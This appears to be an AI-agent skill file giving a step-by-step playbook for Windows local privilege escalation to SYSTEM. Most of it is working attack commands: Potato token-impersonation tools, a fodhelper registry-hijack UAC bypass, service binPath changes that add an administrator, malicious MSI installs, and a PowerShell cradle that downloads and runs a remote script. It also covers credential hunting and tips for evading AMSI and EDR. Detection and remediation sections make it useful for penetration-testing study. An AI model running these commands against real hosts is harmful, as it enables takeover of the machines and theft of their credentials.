---
name: godmode-windows-privesc
description: "Windows local privilege escalation for authorized engagements: exploit service misconfigurations (unquoted service paths, weak service/registry ACLs, modifiable binaries), DLL search-order hijacking, the Potato family for SeImpersonate/SeAssignPrimaryToken abuse (JuicyPotato, PrintSpoofer, RoguePotato, GodPotato, DCOMPotato, JuicyPotatoNG), UAC bypasses (fodhelper, computerdefaults, sdclt, ICMLuaUtil), access-token theft/impersonation, AlwaysInstallElevated, autorun/startup abuse, and credential/registry hunting. Covers enumeration with winPEAS, PowerUp, SharpUp, and accesschk. Load when you have a shell or service account on Windows and need SYSTEM/admin, or are triaging a Windows local-privesc path."
version: "1.0.0"
last_verified: "2026-12-25"
category: privesc
surface: "Windows host (local privilege escalation)"
severity: critical
difficulty: intermediate
triggers:
  - "windows privilege escalation"
  - "privesc windows"
  - "seimpersonate"
  - "juicypotato"
  - "printspoofer"
  - "godpotato"
  - "unquoted service path"
  - "dll hijacking"
  - "uac bypass"
  - "alwaysinstallelevated"
  - "winpeas"
  - "powerup"
  - "token impersonation"
tags:
  - privesc
  - windows
  - post-exploitation
  - local
  - tokens
mitre:
  - T1548.002
  - T1134.001
  - T1134.002
  - T1543.003
  - T1574.001
  - T1574.009
  - T1574.011
  - T1068
cwe:
  - CWE-269
  - CWE-732
  - CWE-426
  - CWE-428
  - CWE-250
owasp:
  - "A01:2021"
capec:
  - CAPEC-233
  - CAPEC-69
tools:
  - winpeas
  - powerup
  - sharpup
  - accesschk
  - godpotato
  - printspoofer
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-linux-privesc
  - godmode-credential-access
  - godmode-persistence
  - godmode-lateral-movement
authorization: required
sources:
  - title: "HackTricks — Windows Local Privilege Escalation"
    url: "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation"
    kind: research
  - title: "PayloadsAllTheThings — Windows Privilege Escalation"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md"
    kind: research
  - title: "itm4n — PrintSpoofer: abusing impersonation privileges on Windows 10 / Server 2019"
    url: "https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/"
    date: "2020-05"
    kind: research
  - title: "GodPotato — LPE from service accounts to SYSTEM (Win8–11, Server 2012–2022)"
    url: "https://github.com/BeichenDream/GodPotato"
    kind: tool
  - title: "DCOMPotato — SeImpersonate via DCOM service objects"
    url: "https://github.com/zcgonvh/DCOMPotato"
    kind: tool
  - title: "PowerSploit PowerUp / PowerShellMafia"
    url: "https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc"
    kind: tool
  - title: "GhostPack SharpUp"
    url: "https://github.com/GhostPack/SharpUp"
    kind: tool
  - title: "PEASS-ng (winPEAS)"
    url: "https://github.com/peass-ng/PEASS-ng"
    kind: tool
  - title: "Microsoft — Sysinternals accesschk"
    url: "https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk"
    kind: docs
  - title: "MITRE ATT&CK — Abuse Elevation Control Mechanism: Bypass UAC (T1548.002)"
    url: "https://attack.mitre.org/techniques/T1548/002/"
    kind: standard
  - title: "MITRE ATT&CK — Access Token Manipulation (T1134)"
    url: "https://attack.mitre.org/techniques/T1134/"
    kind: standard
  - title: "Microsoft — CVE-2021-34527 PrintNightmare (Windows Print Spooler RCE/LPE)"
    url: "https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34527"
    date: "2021-07"
    kind: advisory
---

# Windows Local Privilege Escalation — Offensive Methodology

Windows privesc splits into two worlds. If your shell has **SeImpersonatePrivilege** (IIS app pools, MSSQL, most service accounts), you are one Potato away from SYSTEM — this is the single most common and reliable path. Otherwise, you climb through misconfigurations: weak service/registry ACLs, unquoted paths, modifiable service binaries, DLL hijacks, and installer/autorun flaws. UAC bypass gets you from medium to high integrity as an admin user. This skill is the decision tree from `whoami /priv` to `nt authority\system`.

> **Authorization:** Modifying services, replacing binaries, and installer abuse can break production software. Only run these within a written, authorized scope; prefer non-destructive PoCs and restore any service/binary you change. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Orient:** `whoami /priv`, `whoami /groups`, `systeminfo`, `hostname`. The privilege list decides your fastest path.
2. **If `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` is enabled → Potato to SYSTEM.** Stop here if it works.
3. **If you're an admin at medium integrity → UAC bypass** to high integrity.
4. **Otherwise enumerate:** winPEAS / PowerUp / SharpUp, then triage services, registry, DLLs, autoruns, AlwaysInstallElevated, stored creds.
5. **Match `systeminfo` to missing patches** only as a last resort (kernel/driver exploits are loud and version-fragile).
6. **Prove impact** (SYSTEM shell / `whoami`), then clean up and report with remediation.

---

## Reconnaissance & Surface Mapping

### The privilege check that decides everything

```cmd
whoami /priv
:: SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege  → Potato family → SYSTEM
:: SeBackupPrivilege/SeRestorePrivilege                    → read SAM/SYSTEM, write protected files
:: SeDebugPrivilege                                        → dump LSASS / migrate (usually already admin)
:: SeLoadDriverPrivilege / SeTakeOwnership / SeTcb         → specialized escalation paths
whoami /groups          :: integrity level + group membership (Mandatory Label\...)
```

### Automated enumeration

```cmd
:: winPEAS (exe or bat). Run the quiet/targeted modes where stealth matters.
winPEASx64.exe quiet servicesinfo applicationsinfo
:: PowerUp (PowerShell) — one-shot audit
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('.../PowerUp.ps1'); Invoke-AllChecks"
:: SharpUp (compiled, AMSI-friendlier)
SharpUp.exe audit
:: accesschk (Sysinternals) — authoritative ACL checks
accesschk.exe /accepteula -uwcqv "Authenticated Users" *     :: writable services
accesschk.exe /accepteula -uwdqs "Authenticated Users" c:\   :: writable dirs
```

### Manual essentials

```cmd
systeminfo                                   :: OS build + hotfixes (patch gap)
wmic service get name,pathname,startmode     :: service paths (unquoted?)
sc qc <service>                              :: binary path + start account
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
dir /s *.config *.xml *.ini 2>nul | findstr /i "pass pwd cred"
cmdkey /list                                 :: stored credentials
reg query HKLM /f password /t REG_SZ /s      :: registry-stored creds (winlogon autologon, VNC, PuTTY)
```

---

## Detection & Triage (decision tree)

```
whoami /priv has SeImpersonate/SeAssignPrimaryToken?
    → Potato (PrintSpoofer / GodPotato / DCOMPotato / JuicyPotatoNG) → SYSTEM.   [fastest]
admin user at Medium integrity (UAC)?
    → UAC bypass (fodhelper/computerdefaults/sdclt) → High integrity.
service with weak ACL or modifiable binary?
    → replace/modify binary or sc config binPath → restart → SYSTEM.
unquoted service path + writable intermediate dir?
    → plant C:\Program.exe (or in the gap) → restart → SYSTEM.
app loads a missing/writable DLL (PATH/cwd)?
    → DLL hijack → code as that service/user.
AlwaysInstallElevated = 1 (both HKLM+HKCU)?
    → msiexec a malicious MSI → SYSTEM.
none?  → stored creds / autoruns / scheduled tasks / patch-gap kernel exploit.
```

---

## Exploitation

### 1. Potato family (SeImpersonate / SeAssignPrimaryToken → SYSTEM)

If `whoami /priv` shows **SeImpersonatePrivilege** (default for `IIS APPPOOL\*`, `NT SERVICE\MSSQLSERVER`, `LOCAL SERVICE`, `NETWORK SERVICE`), coerce a SYSTEM authentication and impersonate the token. Pick by OS:

```cmd
:: PrintSpoofer — LOCAL/NETWORK SERVICE → SYSTEM via Print Spooler named pipe. Win10 / Server 2016-2019.
PrintSpoofer.exe -i -c cmd
:: GodPotato — DCOM/named-pipe + RPC. Broadest coverage: Win8-11, Server 2012-2022. Needs a .NET build matching host.
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\windows\temp\rev.exe"
:: DCOMPotato — abuses DCOM service objects (works where spooler is disabled). 
:: JuicyPotatoNG — modern JuicyPotato revival (CLSID + port 10247 trick) for newer builds.
JuicyPotatoNG.exe -t * -p "C:\windows\system32\cmd.exe" -a "/c whoami"
:: RoguePotato — needs an external OXID resolver redirect (port 135). Server 2019.
RoguePotato.exe -r <attacker-ip> -c "{CLSID}" -l 9999
```

Choice guide: **GodPotato** first (widest 2012→2022 / 8→11 coverage, SeImpersonate). **PrintSpoofer** when spooler is running on 2016–2019. **JuicyPotatoNG/DCOMPotato** when the classic COM path is patched or spooler is off. Classic **JuicyPotato** only on older builds (≤ Server 2016 / Win10 1809).

### 2. UAC bypass (admin Medium → High integrity)

For a user in the local Administrators group running at medium integrity (filtered token). Auto-elevating, autoElevate=true binaries that read writable registry/env are the lever:

```cmd
:: fodhelper.exe — no file drop, HKCU hijack of ms-settings shell\open\command
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /ve /d "cmd.exe /c <payload>" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /f
fodhelper.exe
reg delete HKCU\Software\Classes\ms-settings /f   :: clean up
:: computerdefaults.exe — same ms-settings hijack, alternative trigger
:: sdclt.exe — HKCU\Software\Classes\Folder\shell\open\command (older builds)
:: ICMLuaUtil / CMSTP COM-interface bypasses — see UACME technique index
```

UACME (hfiref0x) catalogs 70+ numbered techniques mapped to builds — pick by target build; the registry-hijack family (fodhelper/computerdefaults) is the most reliable and fileless.

### 3. Service misconfigurations

```cmd
:: (a) Weak service ACL — you can change its binPath:
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
sc config <svc> binpath= "cmd /c net localgroup administrators <user> /add"
sc stop <svc> & sc start <svc>
sc config <svc> binpath= "<original>"   :: restore
:: (b) Modifiable service binary — overwrite the EXE the service runs, restart.
:: (c) Weak registry ACL on service — point ImagePath at your binary:
reg add HKLM\SYSTEM\CurrentControlSet\Services\<svc> /v ImagePath /t REG_EXPAND_SZ /d "C:\tmp\p.exe" /f
```

### 4. Unquoted service path

A service path like `C:\Program Files\My App\svc.exe` with no quotes makes Windows try `C:\Program.exe`, then `C:\Program Files\My.exe`, etc. If you can write to any gap directory:

```cmd
wmic service get name,pathname,startmode | findstr /i /v "c:\windows\\" | findstr /i /v """
:: writable gap? drop payload named for the first space-truncated token:
copy payload.exe "C:\Program Files\My.exe"
sc stop <svc> & sc start <svc>
```

### 5. DLL search-order hijacking

An app/service that loads a DLL by name from a writable directory earlier in the search order (its own dir, cwd, PATH):

```cmd
:: find missing DLLs with ProcMon (filter: Result = NAME NOT FOUND, Path ends .dll)
:: drop a proxy DLL exporting a DllMain that runs your payload, named after the missing DLL,
:: into the first writable search-order location, then (re)start the target.
```

Also check **writable PATH directories** (`$env:Path -split ';'`) against services — a writable early-PATH dir enables both DLL and binary hijacks.

### 6. AlwaysInstallElevated

If both keys are `1`, any MSI runs as SYSTEM:

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: build a payload MSI (msfvenom -f msi) then:
msiexec /quiet /qn /i evil.msi
```

### 7. Token manipulation (post-SeImpersonate / with handles)

With `SeDebugPrivilege` or a duplicable SYSTEM token handle, impersonate/steal a primary token (incognito-style). Most Potato tools do this internally; manual token theft is useful when you already hold a privileged process handle.

### 8. Stored credentials & autoruns

```cmd
cmdkey /list                                         :: runas /savecred targets
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" :: DefaultPassword (autologon)
:: PuTTY sessions, VNC, unattend.xml / sysprep.inf, Group Policy Preferences cpassword
dir C:\Windows\Panther\unattend.xml C:\Windows\system32\sysprep\*.xml 2>nul
:: autoruns / startup folder / Run keys writable by you → persistence + escalation on admin logon
```

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **GodPotato** | Win8–11, Server 2012–2022, SeImpersonate | widest Potato coverage; DCOM+RPC token capture |
| ongoing | **JuicyPotatoNG** | newer builds where classic JuicyPotato is dead | CLSID + local OXID trick |
| ongoing | **DCOMPotato** | spooler disabled; service-DCOM objects | SeImpersonate via specific DCOM objects |
| 2020-05 | **PrintSpoofer** | Win10 / Server 2016–2019 | spooler named-pipe impersonation; itm4n |
| 2021-07 | **PrintNightmare (CVE-2021-34527 / CVE-2021-1675)** | Print Spooler unpatched | LPE + RCE via `AddPrinterDriverEx`; MSRC |
| 2022 | **CVE-2022-26904 (User Profile Service)** | Win10/11 pre-patch | race-based LPE (metasploit module) |
| ongoing | **UACME technique index** | per Windows build | fodhelper/computerdefaults most reliable |
| ongoing | **GPP cpassword** | legacy SYSVOL Groups.xml | AES key is public → decrypt to plaintext |

Confirm every patch-level CVE against `systeminfo` hotfixes and the MSRC advisory before relying on it; Potato applicability depends on the *privilege*, not the patch, so check `whoami /priv` first.

---

## Proving Impact (Safe PoC)

- Pop a SYSTEM process and show `whoami` = `nt authority\system`; read a non-sensitive SYSTEM-only resource or a planted canary rather than live secrets.
- For service/registry/binary abuse, **restore** the original `binPath`/ImagePath/binary immediately; log exactly what you changed.
- Avoid adding users to Administrators on production unless required — prefer an in-memory SYSTEM shell. If you add an account, remove it and document it.
- Screenshot `whoami /priv` (before), the exploit command, and `whoami` (after) with a timestamp and the technique name so the blue team can scope.

## Detection / Defender View

- **Sysmon:** Event ID 1 (process create) — `PrintSpoofer`/`GodPotato`/`spoolsv.exe` spawning `cmd`/`powershell` as SYSTEM with an unusual parent (IIS/MSSQL/service account); EID 7 (image load) for DLL hijacks from non-system paths; EID 12/13 (registry) for `ms-settings\shell\open\command`, `AlwaysInstallElevated`, service `ImagePath`/`binPath` changes; EID 17/18 (named pipe) for the Potato pipe-impersonation pattern.
- **Windows Security log:** 4697 (service installed), 4698/4702 (scheduled task), 4688 (process creation; enable command-line auditing) showing `sc config binpath=`, `msiexec /i` of MSIs from temp, `fodhelper.exe`/`computerdefaults.exe` with a medium→high integrity jump; 4672 (special privileges assigned) on anomalous accounts; 4673/4674 (privileged service/object) for SeImpersonate use.
- **EDR telemetry:** token-manipulation / `DuplicateTokenEx`+`CreateProcessAsUser` sequences, LSASS access, child processes of auto-elevating binaries, parent-child integrity-level inversions.
- **Defender ASR rules** and **Attack Surface Reduction** catch much MSI/LOLBin abuse; "Block process creations originating from PSExec and WMI" + "Block credential stealing from lsass".
- **Hunt:** unquoted service paths and weak service ACLs in a config baseline; new/changed service binaries; writable dirs in PATH; GPP cpassword in SYSVOL; HKCU `ms-settings` command hijacks; Potato tool hashes / named-pipe patterns.

## Remediation

- **Remove SeImpersonate/SeAssignPrimaryToken** from accounts that don't need it; run web/db services under least-privilege, managed service accounts (gMSA) and keep them patched. This closes the entire Potato class.
- **Disable the Print Spooler** on servers that don't print (kills PrintSpoofer and PrintNightmare); patch spooler everywhere else.
- **Quote all service paths**; set strong service ACLs (no `Authenticated Users`/`Everyone` write on service config, binary, or registry key); keep service binaries in non-writable dirs.
- **Fix DLL hijacks:** install to protected dirs, use SafeDllSearchMode, full paths, and signed/SxS-manifested loads; remove writable PATH entries.
- **Disable AlwaysInstallElevated** (set both policy keys to 0).
- **Enforce UAC** at the highest practical level; avoid everyday use of accounts in the local Administrators group; apply UACME-mitigating updates; use LAPS for local admin passwords.
- **Remove stored secrets:** no autologon `DefaultPassword`, purge GPP cpassword (KB2962486), clean unattend/sysprep files, audit `cmdkey`.
- **Deploy** Sysmon + EDR with the detections above and maintain a golden service/ACL baseline.

## Engagement Cheatsheet

```cmd
:: 0. orient — privileges decide the path
whoami /priv & whoami /groups & systeminfo
:: 1. SeImpersonate? → SYSTEM now
GodPotato-NET4.exe -cmd "cmd /c whoami"        :: or PrintSpoofer.exe -i -c cmd
:: 2. admin@medium? → UAC bypass
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /ve /d "cmd /c <p>" /f & fodhelper.exe
:: 3. enumerate misconfigs
winPEASx64.exe quiet servicesinfo & SharpUp.exe audit
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
:: 4. abuse: unquoted path / weak svc ACL / DLL hijack / AlwaysInstallElevated
:: 5. prove whoami=SYSTEM, restore changes, report
```

## Pitfalls & OPSEC

- **Check `whoami /priv` before downloading Potatoes** — no SeImpersonate means they won't work, and you'll just drop detectable tooling for nothing.
- **Match GodPotato's .NET build** to the host's installed .NET; wrong runtime = silent failure.
- **Restore everything:** `sc config binpath`, ImagePath, replaced binaries, HKCU `ms-settings` keys, added users. Leaving these is both noisy and damaging.
- **Spooler may be disabled** (post-PrintNightmare hardening) — PrintSpoofer/RoguePotato fail; pivot to GodPotato/DCOMPotato/JuicyPotatoNG.
- **UAC bypass ≠ privesc across users** — it only lifts an admin's own filtered token to high integrity; a standard user still needs a real escalation.
- **Kernel/driver exploits are version-fragile and loud** — verify the build and keep them last.
- **AMSI/EDR** will flag PowerUp/unsigned tooling — prefer compiled SharpUp, obfuscation, or in-memory execution within RoE; expect telemetry regardless.

## Key References

- CWE-269 (improper privilege mgmt), CWE-732 (incorrect permissions), CWE-426 (untrusted search path), CWE-428 (unquoted path); ATT&CK T1548.002, T1134, T1543.003, T1574.001/.009/.011, T1068.
- HackTricks — Windows Local Privilege Escalation — https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation
- PayloadsAllTheThings — Windows Privilege Escalation — https://github.com/swisskyrepo/PayloadsAllTheThings
- itm4n — PrintSpoofer — https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/
- GodPotato — https://github.com/BeichenDream/GodPotato ; DCOMPotato — https://github.com/zcgonvh/DCOMPotato
- PowerUp — https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc ; SharpUp — https://github.com/GhostPack/SharpUp
- winPEAS — https://github.com/peass-ng/PEASS-ng ; accesschk — https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk
- UACME (UAC bypass index) — https://github.com/hfiref0x/UACME
- MSRC — PrintNightmare CVE-2021-34527 — https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34527
